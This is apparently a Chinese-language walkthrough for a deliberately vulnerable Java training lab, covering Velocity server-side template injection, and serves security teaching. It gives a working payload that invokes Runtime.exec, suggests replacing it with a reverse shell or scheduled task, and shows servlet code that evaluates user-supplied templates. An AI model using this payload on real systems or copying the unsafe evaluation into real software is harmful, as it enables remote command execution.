# 简介

SSTI（Server-Side Template Injection）是一种常见的Web应用程序漏洞，攻击者可以通过SSTI漏洞在Web应用程序中注入恶意模板代码，从而执行任意的命令或者获取敏感信息。JAVA SSTI注入漏洞是指在Java应用程序中存在SSTI漏洞的情况。
在Java应用程序中，常见的模板引擎包括Thymeleaf、FreeMarker、Velocity等。这些模板引擎在处理模板时，通常会将用户输入的数据作为变量传递到模板中进行解析。如果开发人员没有对用户输入进行充分的过滤和验证，攻击者就可以通过构造恶意的模板代码，来执行任意的命令或者获取敏感信息。

# 攻略

## 1）动态使用表达式

> 考察：Velocity 模板注入

参考payload：`#set($e="e");$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("calc")`

PS：这是Windows才有的命令`calc`，如果你是按照安装文档安装的，请更换成Linux命令，可以是反弹shell、写计划任务。

![image-20240726152216958](https://github.com/en0th/ElectricRat/blob/master/pic/image-20240726152216958.png)

# 开发思路

SSTI模板注入在 Python Flask/Django 和 PHP 中非常常见。一旦模板引擎可以调用对象，那么便有办法构造命令执行。在GIthub上有不同模板引擎不同的 Payload，可以针对不同的模板引擎进行尝试。
代码来源：`com/pika/electricrat/ssti/SSTIServlet.java`

```
public void showTemple(HttpServletRequest request, HttpServletResponse response) throws ServletException, IOException {
    // #set($e="e");$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("calc")
    // #set+($exp+=+"exp");$exp.getClass().forName("java.lang.Runtime").getRuntime().exec("calc");
    String template = request.getParameter("template");
    Velocity.init();
    VelocityContext context = new VelocityContext();
    StringWriter sw = new StringWriter();
    Velocity.evaluate(context, sw, "test", template);
}
```

如果需要向用户公开模板编辑，可以选择无逻辑的模板引擎，如 Handlebars、Moustache 等。甚至使用 Vue 等前端框架。